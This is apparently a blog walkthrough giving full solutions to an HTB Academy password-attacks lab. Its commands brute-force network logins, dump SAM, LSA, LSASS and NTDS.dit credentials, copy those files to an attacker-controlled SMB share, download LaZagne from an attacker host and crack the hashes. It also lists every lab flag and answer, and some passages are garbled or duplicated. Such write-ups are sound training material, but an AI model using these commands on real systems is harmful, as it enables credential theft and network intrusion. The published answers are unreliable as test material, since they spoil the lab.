# HTB Labs: Part 19 - Password Attacks - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-19-password-attacks/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 19 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into Password Attacks (Tier II • Medium • Offensive). We break down the underlying mechanics of offline password cracking, hash identification, John the Ripper, Hashcat, Windows credential dumping (SAM, LSASS), and Linux shadow parsing, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | Password Attacks |

| Official HTB Academy Track | https://academy.hackthebox.com/module/147 |

| Curriculum Tier & Difficulty | Tier II • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 19 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Hash Identification: Fingerprints cryptographic hash algorithms (MD5, SHA-256, NTLM, Kerberos, bcrypt) using `hashid` and `hash-identifier`.

- Offline Cracking with Hashcat: Weaponizes GPU acceleration across attack modes: dictionary (`-a 0`), combinator (`-a 1`), mask (`-a 3`), and rule-based.

- John the Ripper Operations: Converts encrypted formats (ZIP, KeePass, SSH keys, PDF) into crackable hashes using `*2john` utilities.

- Windows Credential Extraction: Dumps local SAM database hashes, parses LSASS memory handles, and extracts DPAPI secrets.

- Custom Wordlist Generation: Generates targeted wordlists based on target OSINT using `cewl` and rule-based permutations.

## Executive Summary & Assessment Scope

Capturing password hashes is common during penetration testing, but transforming those cryptographic digests into plaintext credentials requires structured offline cracking tradecraft.

This module deconstructs password cracking methodologies and tooling. We examine hash formats, optimize GPU cracking workflows with Hashcat, leverage John the Ripper for specialty archives, extract Windows SAM and LSASS credentials, and crack protected hashes to obtain all assessment flags.

## Hands-on Lab Walkthrough & Methodology

### Password Attacks

#### Technical Methodology & Exploit Execution:

```
1
ssh <username>@<target-IP>
```

and then we will be requested to enter the password.
For windows – we will use xfreerdp with the command:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```

Throughout the module, those steps will be referred as ‘login to the
Linux/Windows target machine’.

In our disposal – we are provided by the module with resources folder –
containing ‘password.list’, ‘username.list’ and ‘custom.rule’. unless specified
otherwise, all mentions for username or password wordlists – those lists are
referred as default wordlists.

### Network Services

Lab Question (Page 2): Find the user for the WinRM service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Flag / Answer: `HTB{That5Novemb3r}`

#### Technical Methodology & Exploit Execution:

first we need to obtain credentials, we will use crackmapexec, we will run on the pwnbox the command:

```
1
2
crackmapexec winrm <target-IP> -u username.list -p
password.list | grep '+'
```

to bruteforce the WinRM service for credentials. We will use the default
wordlists, and grep for the ‘+’ character – indicating successful hit:

We have a hit! john:November
Let’s enter to the powershell with its credentials via WinRM service, using ‘evil-
winRM’ tool:

```
1
evil-winrm -i <target-IP> -u john -p november
```

Log in successful, we have a poweshell to john’s user.

[img: Figure 2.1 — Lab execution and output verification (Page 2)]

[img: Figure 2.2 — Lab execution and output verification (Page 2)]
Figure 2.2 — Lab execution and output verification (Page 2)

Lab Question (Page 3): Find the user for the SSH service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Flag / Answer: `HTB{Let5R0ck1t}`

#### Technical Methodology & Exploit Execution:

```
1
Get-ChildItem -Path C:\Users\john -Filter "flag.txt" -Recurse -Force -ErrorAction SilentlyContinue | Select-Object
```

-ExpandProperty FullName
The command will look through john’s folder for the file ‘flag.txt’ (including
searching hidden files (‘-Forced’):

We found the flag at john’s Desktop! Let’s get the flag with ‘cat’:

```
1
cat C:\Users\john\Desktop\flag.txt
```

Lab Question: Find the user for the SSH service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Flag / Answer: `HTB{Let5R0ck1t}`

#### Technical Methodology & Exploit Execution:

We will use hydra password cracking tool – we will use the command:

```
1
hydra -L username.list -P password.list ssh://<target-IP>
```

to bruteforce the ssh service with the default username and credential lists,
after some bruteforcing we will get:

dennis:rockstar credentials

[img: Figure 3.1 — Lab execution and output verification (Page 3)]
Figure 3.1 — Lab execution and output verification (Page 3)

[img: Figure 3.2 — Lab execution and output verification (Page 3)]
Figure 3.2 — Lab execution and output verification (Page 3)

[img: Figure 3.3 — Lab execution and output verification (Page 3)]
Figure 3.3 — Lab execution and output verification (Page 3)

we will use the command

```
1
ssh dennis@<target-IP>
```

and then we will be prompted for a fingerprint (enter yes) and then prompted
for password – where we enter the password ‘rockstar’:

We are in.
Our default CLI within the target machine is cmd, we will enter ‘powershell’ to
change the CLI to powershell, then I assumed the flag is also in desktop get the
flag directly without ‘searching’ first:

```
1
cat Desktop\flag.txt
```

the command works because our default path is dennis’s home folder:

[img: Figure 4.1 — Lab execution and output verification (Page 4)]
Figure 4.1 — Lab execution and output verification (Page 4)

[img: Figure 4.2 — Lab execution and output verification (Page 4)]
Figure 4.2 — Lab execution and output verification (Page 4)

Lab Question (Page 5): Find the user for the RDP service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Flag / Answer: `HTB{R3m0t3DeskIsw4yT00easy}`

#### Technical Methodology & Exploit Execution:

the bruteforce command is very similar to the ssh command – also
using hydra:

```
1
hydra -L username.list -P password.list rdp://<target-IP>
```

after a minute or 2:

We get the credentials chris:789456123.
Let’s run xfree RDP:

```
1
xfreerdp /v:<Target IP> /u:chris /p:789456123 /dynamic-resolution
```

we will be prompted for confirmation, enter ‘Y’, and we are at chris’s rdp
desktop:

the flag is right here, let’s open it:

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

[img: Figure 5.3 — Lab execution and output verification (Page 5)]
Figure 5.3 — Lab execution and output verification (Page 5)

Lab Question (Page 6): Find the user for the SMB service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Flag / Answer: `HTB{S4ndM4ndB33}`

#### Technical Methodology & Exploit Execution:

for the SMB bruteforce hydra won’t work, we will use Metasploit
instead – we will execute Metasploit with:

```
1
msfconsole
```

command, then we will enter the settings:

```
1
2
3
4
use auxiliary/scanner/smb/smb_login
set user_file username.list
set pass_file password.list
set rhosts <target-IP>
```

and then:

```
1
run
```

The bruteforce is a it problematic as failed attempts are displayed as well
flooding the terminal, either way we have the credentials: cassie:12345678910
Ok now that we have the credentials – let’s obtain the shares list:

```
1
2
crackmapexec smb <target-IP> -u "cassie" -p "12345678910" --
shares
```

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

[img: Figure 6.2 — Lab execution and output verification (Page 6)]
Figure 6.2 — Lab execution and output verification (Page 6)

let’s enter CASSIE share, and get the flag:

```
1
smbclient -U cassie \\\\<target-IP>\\CASSIE
```

we will be prompted for the password – enter it:

And we are in the smb server, in the smb server CLI: we run

```
1
ls
```

to confirm flag existence:

Then we get the flag to our machine:
get flag.txt

Now the flag is our machine, on the pwnbox terminal - we can confirm with ls,
when confirm – we cat it:

```
1
2
ls flag.txt
cat flag.txt
```

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

[img: Figure 7.2 — Lab execution and output verification (Page 7)]
Figure 7.2 — Lab execution and output verification (Page 7)

[img: Figure 7.3 — Lab execution and output verification (Page 7)]
Figure 7.3 — Lab execution and output verification (Page 7)

[img: Figure 7.4 — Lab execution and output verification (Page 7)]
Figure 7.4 — Lab execution and output verification (Page 7)

[img: Figure 7.5 — Lab execution and output verification (Page 7)]
Figure 7.5 — Lab execution and output verification (Page 7)

### Password Mutations

Lab Question (Page 8): Create a mutated wordlist using the files in the ZIP file under “Resources” in the top right corner of this section. Use this wordlist to brute force the password for the user “sam”. Once successful, log in with SSH and submit the contents of the flag.txt file as your answer.

Flag / Answer: `HTB{P455_Mu7ations}`

#### Technical Methodology & Exploit Execution:

First we will have to prepare the mutated password list, to be called
‘mut_password.list’ – for that we will require the original ‘password.list’, and
the other file from the resources folder – ‘custom.rule’ to create a mutated
password list – which is basically the process of taking every word within the
password list, and ‘transform’ it to variant more fit to comply with password
policies, for example ‘Yigritte’  →  ‘Y1gritt3@’.
‘custom.rule’ is the set of rules to which variants every password will be
mutated to. Of course ‘custom.rule’ may have more than a single rule so the
output password lists with the mutated variants of the original passwords will
contain far more values than the original list.
To mutate our password list we will use the hashcat command:

```
1
2
hashcat --force password.list -r custom.rule --stdout | sort
-u > mut_password.list
```

and we will get the output file ‘mut_password.list’.
running line count (‘wc -l’) on that file will reveal:

94044 values, brute forcing them all in a single chunk will take far too long.
So what I did is to split the ‘mut_password.list’ to sub-lists based on the
character lengths for each value.
After some trial and error – I will tell you up front that the correct password
has more than 10 characters – so we will create a sub-list of
‘mut_password.list’ – called ‘mut_password2.list’, which will contain only the
values whose length is 10 characters or more. For that we will use the
command:

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

```
1
awk 'length($0) >= 10' mut_password.list > mut_password2.list
```

running line count on the sub-mutated list:

Will reveal that there are 55711 values, almost half than the original list’s
length.
However, ssh default brute-force it will still be very slow.
Operating on the assumption that the target user, in this case ‘sam’ is using the
same password for multiple services – we will bruteforce another service,
which the process of bruteforce it is much faster.
Let’s check the target runs ‘ftp’ service – port 21:

Good, ‘ftp’ is up and running we will brute force that instead of ‘ssh’ – ftp brute
forcing is much faster.
We will also set high number of threads working on the bruteforce, the default
is 16, we will set the amount of threads to 48:

```
1
hydra -l sam -P mut_password2.list ftp://<target-IP> -t 48
```

we use hydra to bruteforce ‘sam’ password with ‘mutated_password2.list’ –
the mutated password which contains the values of 10 characters long or
more, on ftp service, with 48 threads (64 works too, but in this writeup I did
with 48).
After approximately 15 minutes of bruteforcing:

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

[img: Figure 9.2 — Lab execution and output verification (Page 9)]
Figure 9.2 — Lab execution and output verification (Page 9)

[img: Figure 9.3 — Lab execution and output verification (Page 9)]
Figure 9.3 — Lab execution and output verification (Page 9)

Ok we have sam’s ftp password, time to check if sam really uses the same
password for all of his services, let’s attempt to login to his ssh account with the
password, we will run the command

```
1
ssh sam@<target-IP>
```

and then we will be prompted for the password, (and fingerprint confirmation
– enter ‘yes’), when entered:

.
.

We are in!
Let’s run the commands:
pwd

```
1
find . -type f -name flag.txt 2>/dev/null
```

pwd will tell us our present working directory (which will be sam’s working
directory), and the find command will locate the flag somewhere within the
present working directory (denoted as ‘.’), in this case – ‘/home/sam’:

Ok the file is within the ‘smb’ directory.
Let’s get the with

```
1
cat smb/flag.txt
```

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

[img: Figure 10.3 — Lab execution and output verification (Page 10)]
Figure 10.3 — Lab execution and output verification (Page 10)

[img: Figure 10.4 — Lab execution and output verification (Page 10)]
Figure 10.4 — Lab execution and output verification (Page 10)

### Password Reuse / Default Passwords

Lab Question (Page 11): Use the user’s credentials we found in the previous section and find out the credentials for MySQL. Submit the credentials as the answer. (Format: `<username>`:`<password>`)

Flag / Answer: `superdba:admin`

#### Technical Methodology & Exploit Execution:

we need to get a list of default passwords to various services to check
from, such a list can be found here.
We download it, cd our way to the repository directory.
If required – as install the required modules to run the tool

```
1
pip3 install -r requirements.txt
```

*follow the repository README for more detailed instructions. *
Once everything is ready, we run the command:
creds search MySQL

Ok we have several possible options. We will need to check them to see what
credentials takes us in to the mysql.
First we will ssh login to ‘sam’ account via the previous obtained credentials
and the same method.
Once in, we run the command

```
1
mysql -u <user> -p<password>
```

*pay attention there is no space between the ‘-p’  and the password. *
Ok let’s test the first three options:

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

All failed – access denied.

Let’s test the fourth option – superdba:admin:

Success! We are in, the MySQL credentials are superdba:admin.

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

[img: Figure 12.2 — Lab execution and output verification (Page 12)]
Figure 12.2 — Lab execution and output verification (Page 12)

### Attacking SAM

Lab Question (Page 13): Where is the SAM database located in the Windows registry? (Format: ***)

Flag / Answer: `HKLM\SAM`

#### Technical Methodology & Exploit Execution:

Method 1: In the HTB-Academy Windows Privilege Escalation Writeup I made,
page 124 – I extracted the SAM File from the registry, so the command I run
was:

```
1
reg save HKLM\SAM C:\Tools\SAM
```

Method 2: directly from the section:

Method 3: let’s ask the GPT:

[img: Figure 13.1 — Lab execution and output verification (Page 13)]
Figure 13.1 — Lab execution and output verification (Page 13)

[img: Figure 13.2 — Lab execution and output verification (Page 13)]
Figure 13.2 — Lab execution and output verification (Page 13)

Lab Question (Page 14): Apply the concepts taught in this section to obtain the password to the ITbackdoor user account on the target. Submit the clear-text password as the answer.

Flag / Answer: `matrix`

#### Technical Methodology & Exploit Execution:

First, let’s RDP to the target Windows machine using the provided
credentials (‘bob’)

We will first have to acquire ‘ITbackdoor’ NTLM hash:
Method 1: We will use similar method I did in HTB-Academy Windows Privilege
Escalation Writeup (page 124)  – first on the target machine we will open powershell as ADMINISTRATOR in ‘C:\Users\bob\Documents’, then we will run
the commands:

```
1
2
3
reg save HKLM\SAM .\SAM
reg save HKLM\SECURITY .\SECURITY
reg save HKLM\SYSTEM .\SYSTEM
```

*we can confirm saving with ‘ls’ or looking visually at the directory. *
Now let’s transfer the files to our attacking pwnbox using SMB share (in a bit
different way used on the Windows Privilege Escalation writeup equivalent task
(page 124)).
On the pwnbox, we will run the command:

```
1
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support CompData ./
```

where ‘./’ is the pwnbox user’s home directory, and ‘CompData’ is the name of
the share:

[img: Figure 14.1 — Lab execution and output verification (Page 14)]
Figure 14.1 — Lab execution and output verification (Page 14)

Now our share is up and running, when there are incoming files, incoming
uploads will be displayed.
On the target machine, we run the commands:
move SAM \`<attacker-IP>`\CompData
move SECURITY \`<attacker-IP>`\CompData
move SYSTEM \`<attacker-IP>`\CompData
the command will move the files from bob’s documents folder (where they
were saved), to the share – where they are essentially uploaded to the attacker
machine:

On the server will be notified (for each uploaded file):

And when done, we can confirm with ‘ls S*’ (look for all files which begin with
‘S’):

[img: Figure 15.1 — Lab execution and output verification (Page 15)]
Figure 15.1 — Lab execution and output verification (Page 15)

[img: Figure 15.2 — Lab execution and output verification (Page 15)]
Figure 15.2 — Lab execution and output verification (Page 15)

[img: Figure 15.3 — Lab execution and output verification (Page 15)]
Figure 15.3 — Lab execution and output verification (Page 15)

[img: Figure 15.4 — Lab execution and output verification (Page 15)]
Figure 15.4 — Lab execution and output verification (Page 15)

#### Technical Methodology & Exploit Execution:

```
1
2
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -sam SAM -security SECURITY
-system SYSTEM LOCAL
```

We are looking for the NTLM hash of ‘ITbackdoor’, which is marked at the
screenshot above.

Method 2:
we will use crackmapexec:

```
1
2
crackmapexec smb <target-IP> --local-auth -u bob -p
HTB_@cademy_stdnt! --sam
```

*the user’s credentials are built in on the command. *:

The ITbackdoor NTLM hash is marked, right at the end.

[img: Figure 16.1 — Lab execution and output verification (Page 16)]
Figure 16.1 — Lab execution and output verification (Page 16)

[img: Figure 16.2 — Lab execution and output verification (Page 16)]
Figure 16.2 — Lab execution and output verification (Page 16)

Lab Question (Page 17): Dump the LSA secrets on the target and discover the credentials stored. Submit the username and password as the answer. (Format: username:password, Case-Sensitive)

Flag / Answer: `frontdesk:Password123`

#### Technical Methodology & Exploit Execution:

```
1
sudo hashcat -m 1000 hash.txt rockyou.txt
```

And here is the cracked password of ‘ITbackdoor’

Lab Question: Dump the LSA secrets on the target and discover the credentials stored. Submit the username and password as the answer. (Format: username:password, Case-Sensitive)

Flag / Answer: `frontdesk:Password123`

#### Technical Methodology & Exploit Execution:

We will use crackmapexec, similar command to the hash dumping:

```
1
2
crackmapexec smb <target-IP> --local-auth -u bob -p
HTB_@cademy_stdnt! --lsa
```

the difference is here we have the ‘–lsa’ for gettings the credentials:

*
*

And we have the credentials frontdesk:Password123 (the other method
suggested by the section is probably using secretdump, however while the
password ‘Password123’ is discovered there, it says ‘unknown user’, yes – extra
steps can be taken to attain the user, but it will not be covered here).

[img: Figure 17.1 — Lab execution and output verification (Page 17)]
Figure 17.1 — Lab execution and output verification (Page 17)

[img: Figure 17.2 — Lab execution and output verification (Page 17)]
Figure 17.2 — Lab execution and output verification (Page 17)

[img: Figure 17.3 — Lab execution and output verification (Page 17)]
Figure 17.3 — Lab execution and output verification (Page 17)

### Attacking LSASS

Lab Question (Page 18): What is the name of the executable file associated with the Local Security Authority Process?

Flag / Answer: `lsass.exe`

#### Technical Methodology & Exploit Execution:

‘LSASS is a subsystem of local security authority’

Lab Question: Apply the concepts taught in this section to obtain the password to the Vendor user account on the target. Submit the clear-text password as the answer. (Format: Case sensitive)

Flag / Answer: `Mic@123`

#### Technical Methodology & Exploit Execution:

First, we will RDP to the target Windows machine with ‘htb-student’
provided credentials.
Now the objective is to get lsass dmp.
We will open the task manager, and on ‘Processes’ tab – we will look for the
process: ‘Local Security Authority Process’

Right click it, and select ‘Create dump file’

[img: Figure 18.1 — Lab execution and output verification (Page 18)]
Figure 18.1 — Lab execution and output verification (Page 18)

[img: Figure 18.2 — Lab execution and output verification (Page 18)]
Figure 18.2 — Lab execution and output verification (Page 18)

When completed – we will get a completion message including the folder the
DMP file was saved to:

Going to the folder:

Here it is.
Let’s use the same ‘smb’ method to transfer the file to the attacking pwnbox, as
we did in ‘Attacking SAM’ section (the steps will not be repeated here, but full
details refer to that section), but here are the necessary transfer commands:
Server:

```
1
2
3
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support CompData ./
Client:
move lsass.dmp \\`<attacker-IP>`\CompData
```

when the file is transferred – it will be on the attacking pwnbox:

Once we have it, we will use the tool ‘pypykatz’ (python implementation of
‘mimikatz’) to process the dmp.
‘pypykatz’ is not preinstalled in the attacking pwnbox, we will have to install it
with pip:

```
1
pip3 install pypykatz
```

when installed -  we will run pypykatz to analyze the lsass data.

[img: Figure 19.1 — Lab execution and output verification (Page 19)]
Figure 19.1 — Lab execution and output verification (Page 19)

[img: Figure 19.2 — Lab execution and output verification (Page 19)]
Figure 19.2 — Lab execution and output verification (Page 19)

[img: Figure 19.3 — Lab execution and output verification (Page 19)]
Figure 19.3 — Lab execution and output verification (Page 19)

#### Technical Methodology & Exploit Execution:

pypykatz lsa minidump lsass.dmp | grep Vendor -B 4
the grep Vendor -B 4 is to display only 4 lines surrounding every occurrences of
the word ‘Vendor’ within the output, so we will not be overflooded t with
irrelevant data:

We have the NTLM hash. Let’s put the hash in ‘hash.txt’ and download rockyou
wordlist. Then we run the hashcat command:

```
1
sudo hashcat -m 1000 hash.txt rockyou.txt
```

*Note – don’t bother with the sha1 hash, it won’t work (well for me it didn’t). *

[img: Figure 20.1 — Lab execution and output verification (Page 20)]
Figure 20.1 — Lab execution and output verification (Page 20)

[img: Figure 20.2 — Lab execution and output verification (Page 20)]
Figure 20.2 — Lab execution and output verification (Page 20)

### Attacking Active Directory & NTDS.dit

Lab Question (Page 21): What is the name of the file stored on a domain controller that contains the password hashes of all domain accounts? (Format: **.*)

Flag / Answer: `NTDS.dit`

#### Technical Methodology & Exploit Execution:

‘NT Directory Services (NTDS) is the directory service used with AD to find &
organize network resources. Recall that NTDS.dit file is stored at %systemroot%/ntds on the
domain controllers in a forest. The .dit stands for directory information tree. This is the
primary database file associated with AD and stores all domain usernames, password
hashes, and other critical schema information. If this file can be captured, we could
potentially compromise every account on the domain similar to the technique we covered in
this module’s Attacking SAM section. As we practice this technique, consider the importance
of protecting AD and brainstorm a few ways to stop this attack from happening.’

Lab Question: Submit the NT hash associated with the Administrator user from the example output in the section reading.

Flag / Answer: `64f12cddaa88057e06a81b54e73b949b`

#### Technical Methodology & Exploit Execution:

Let’s take a look on the section’s example output of NTDS.dit dump:

The NTLM hash is the second hash, so we will take it from the Administrator’s
line.

[img: Figure 21.1 — Lab execution and output verification (Page 21)]
Figure 21.1 — Lab execution and output verification (Page 21)

Lab Question (Page 22): On an engagement you have gone on several social media sites and found the Inlanefreight employee names: John Marston IT Director, Carol Johnson Financial Controller and Jennifer Stapleton Logistics Manager. You decide to use these names to conduct your password attacks against the target domain controller. Submit John Marston’s credentials as the answer. (Format: username:password, Case-Sensitive)

Flag / Answer: `jmarston:P@ssword!`

#### Technical Methodology & Exploit Execution:

first, we will have to compile a list of possible usernames based on
their names. Our current target is ‘John Marston’. Let’s make a file ‘names.txt’
and but its name in there:

Now, we will download the tool ‘Username Anarchy’ which will do the
compilation for us, we will use the command:

```
1
./username-anarchy-master/username-anarchy -i names.txt > usernames.txt
```

*The executable is within ‘username-anarchy-master’ folder. *
We will output the results to a file called ‘usernames.txt’.

When finishes – let’s observe the ‘usernames.txt’ content:

[img: Figure 22.1 — Lab execution and output verification (Page 22)]
Figure 22.1 — Lab execution and output verification (Page 22)

[img: Figure 22.2 — Lab execution and output verification (Page 22)]
Figure 22.2 — Lab execution and output verification (Page 22)

Lab Question (Page 23): Capture the NTDS.dit file and dump the hashes. Use the techniques taught in this section to crack Jennifer Stapleton’s password. Submit her clear- text password as the answer. (Format: Case-Sensitive)

Flag / Answer: `Winter2008`

#### Technical Methodology & Exploit Execution:

ok we need to obtain the NTDS.dit and transfer it to out attacking
pwnbox for cracking.
Method 1: we will have to login using ‘John Marston’ credentials that we had
just obtained, but to what service?
Let’s run nmap:

```
1
nmap <target-IP> -sV -p 1-7500
```

to scan the first 7500 ports of our target machine (with extended inspection):

[img: Figure 23.1 — Lab execution and output verification (Page 23)]
Figure 23.1 — Lab execution and output verification (Page 23)

#### Technical Methodology & Exploit Execution:

```
1
evil-winrm -i <target-IP> -u jmarston -p 'P@ssword!'
```

using the obtained credentials:

We are in. let’s obtain the credentials – for that we will need not only the
NTDS.dit, but also SYSTEM (yes – ‘C:\Windows\syste32\config\SYSTEM’)
We will have to see what privileges our user has, we will run the commands:

```
1
net localgroup
```

for our local group privileges
or

```
1
net user jmarston
```

for domain privileges

[img: Figure 24.1 — Lab execution and output verification (Page 24)]
Figure 24.1 — Lab execution and output verification (Page 24)

[img: Figure 24.2 — Lab execution and output verification (Page 24)]
Figure 24.2 — Lab execution and output verification (Page 24)

local group privileges output:

Our user belongs to Administrator group.

Domain groups:

*
*

Our user belongs to Domain Admins group within the domain.
Each of the groups (Administrators, Domain Admins) is enough to acquire the
NTDS.dit file and SYSTEM, however it is still good practice to check for both.
In previous sectioned we extracted SYSTEM with administrator powershell –
getting directly from the registry, however in here we will obtain it with the
same method we will obtain NTDS.dit.
Extracting NTDS.dit from the registry as we did to SAM/SECURITY/SYSTEM is
not as simple, we will use another method – shadow copy (basically a snapshot
of the system files or volumes).

[img: Figure 25.1 — Lab execution and output verification (Page 25)]
Figure 25.1 — Lab execution and output verification (Page 25)

[img: Figure 25.2 — Lab execution and output verification (Page 25)]
Figure 25.2 — Lab execution and output verification (Page 25)

[img: Figure 25.3 — Lab execution and output verification (Page 25)]
Figure 25.3 — Lab execution and output verification (Page 25)

#### Technical Methodology & Exploit Execution:

vssadmin CREATE SHADOW /For=C:

We can observe our created Volume’s Name is ‘HarddiskVolumeShadowCopy1’
Then we take the necessary files to ‘C:\NTDS’, using the commands:

```
1
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS \NTDS.dit c:\NTDS\NTDS.dit
```

```
1
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\syst em32\config\SYSTEM c:\NTDS\SYSTEM (the format is 'HarddiskVolumeShadowCopyX')
```

And here is the copy confirmation:

[img: Figure 26.1 — Lab execution and output verification (Page 26)]
Figure 26.1 — Lab execution and output verification (Page 26)

[img: Figure 26.2 — Lab execution and output verification (Page 26)]
Figure 26.2 — Lab execution and output verification (Page 26)

[img: Figure 26.3 — Lab execution and output verification (Page 26)]
Figure 26.3 — Lab execution and output verification (Page 26)

[img: Figure 26.4 — Lab execution and output verification (Page 26)]
Figure 26.4 — Lab execution and output verification (Page 26)

Now, we will use the usual smb method used in previous section to transfer the
NTDS.dit and SYSTEM from the target machine to the attacking pwnbox:

Server:

```
1
2
3
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support CompData ./
Client:
move C:\NTDS\NTDS.bit \\<attacker-IP>\CompData move C:\NTDS\NTDS.bit \\<attacker-IP>\CompData
```

when transferred – the file will be on the attacking pwnbox:

Now time for secretdump analysis of the dump:

```
1
secretsdump.py -ntds NTDS.dit -system SYSTEM LOCAL
```

[img: Figure 27.1 — Lab execution and output verification (Page 27)]
Figure 27.1 — Lab execution and output verification (Page 27)

[img: Figure 27.2 — Lab execution and output verification (Page 27)]
Figure 27.2 — Lab execution and output verification (Page 27)

[img: Figure 27.3 — Lab execution and output verification (Page 27)]
Figure 27.3 — Lab execution and output verification (Page 27)

#### Technical Methodology & Exploit Execution:

```
1
crackmapexec smb <target-IP> -u jmarston -p P@ssword! --ntds
```

Method 2 is of course much faster, and in real case I would pick that method as
default, but its important to show both possible methods to obtain ‘Jennifer
Stapleton’ NTLM hash.

Now that we have the  hash – time to crack it (using rockyou password list), we
will use the same steps done in previous NTLM hash cracking (using hashcat):

```
1
sudo hashcat -m 1000 hash.txt rockyou.txt
```

[img: Figure 28.1 — Lab execution and output verification (Page 28)]
Figure 28.1 — Lab execution and output verification (Page 28)

[img: Figure 28.2 — Lab execution and output verification (Page 28)]
Figure 28.2 — Lab execution and output verification (Page 28)

### Credential Hunting in Windows

Lab Question (Page 29): What password does Bob use to connect to the Switches via SSH? (Format: Case-Sensitive)

Flag / Answer: `WellConnected123`

#### Technical Methodology & Exploit Execution:

First, we will RDP to the target windows machine with the credentials
of ‘bob’, provided to us.
In bob’s Desktop:

We see ‘WorkStuff’ folder – let’s check that out:
In it wee creds folder:

And in it..

[img: Figure 29.1 — Lab execution and output verification (Page 29)]
Figure 29.1 — Lab execution and output verification (Page 29)

[img: Figure 29.2 — Lab execution and output verification (Page 29)]
Figure 29.2 — Lab execution and output verification (Page 29)

Lab Question (Page 30): What is the GitLab access code Bob uses? (Format: Case-Sensitive)

Flag / Answer: `3z1ePfGbjWPsTfCsZfjy`

#### Technical Methodology & Exploit Execution:

looking again at WorkStuff Folder:

Below Creds we have another file – ‘GitlabAccessCodeJustIncase’:

[img: Figure 30.1 — Lab execution and output verification (Page 30)]
Figure 30.1 — Lab execution and output verification (Page 30)

[img: Figure 30.2 — Lab execution and output verification (Page 30)]
Figure 30.2 — Lab execution and output verification (Page 30)

[img: Figure 30.3 — Lab execution and output verification (Page 30)]
Figure 30.3 — Lab execution and output verification (Page 30)

[img: Figure 30.4 — Lab execution and output verification (Page 30)]
Figure 30.4 — Lab execution and output verification (Page 30)

Lab Question (Page 31): What credentials does Bob use with WinSCP to connect to the file server? (Format: username:password, Case-Sensitive)

Flag / Answer: `ubuntu:FSadmin123`

#### Technical Methodology & Exploit Execution:

We will use the tool ‘LaZagne’ credentials searcher tool.
The tool is not pre-installed in the target machine. we will have to download it
there.
We download the tool to the pwnbox (from the link above), and then we will
have to bring it to the target machine.
On the pwnbox we will initiate python server:

```
1
python -m http.server 8080
```

and on the target machine client we will download the tool with the command:

```
1
iwr -uri http://<attacker-IP>:8080/LaZagne.exe -outfile
```

LaZagne.exe

when the tool is downloaded to the target machine, we will run it with the
command:
start lazagne.exe all
a new terminal will be opened:

Showing the credentials to the WinSCP server.

[img: Figure 31.1 — Lab execution and output verification (Page 31)]
Figure 31.1 — Lab execution and output verification (Page 31)

Lab Question (Page 32): What is the default password of every newly created Inlanefreight Domain user account? (Format: Case-Sensitive)

Flag / Answer: `Inlanefreightisgreat2022`

#### Technical Methodology & Exploit Execution:

investigating bob’s files further, we can observe in ‘C:' a folder called
‘Automations&Scripts’:

This ‘BulkAddADusers’ script looks interesting:

Let’s open it:

This active directory user adding script has default hard coded password.

[img: Figure 32.1 — Lab execution and output verification (Page 32)]
Figure 32.1 — Lab execution and output verification (Page 32)

[img: Figure 32.2 — Lab execution and output verification (Page 32)]
Figure 32.2 — Lab execution and output verification (Page 32)

[img: Figure 32.3 — Lab execution and output verification (Page 32)]
Figure 32.3 — Lab execution and output verification (Page 32)

Lab Question (Page 33): What are the credentials to access the Edge-Router? (Format: username:password, Case-Sensitive)

Flag / Answer: `edgeadmin:Edge@dmin123!`

#### Technical Methodology & Exploit Execution:

in the Desktop we have Visual Studio code:

Let’s open it.
The title is immediate giveaway:

EdgeRouterConfigs..
Let’s take a look at the content:

[img: Figure 33.1 — Lab execution and output verification (Page 33)]
Figure 33.1 — Lab execution and output verification (Page 33)

[img: Figure 33.2 — Lab execution and output verification (Page 33)]
Figure 33.2 — Lab execution and output verification (Page 33)

[img: Figure 33.3 — Lab execution and output verification (Page 33)]
Figure 33.3 — Lab execution and output verification (Page 33)

### Credential Hunting in Linux

Lab Question (Page 34): Examine the target and find out the password of the user Will. Then, submit the password as the answer.

Flag / Answer: `TUqr7QfLTLhruhVbCP`

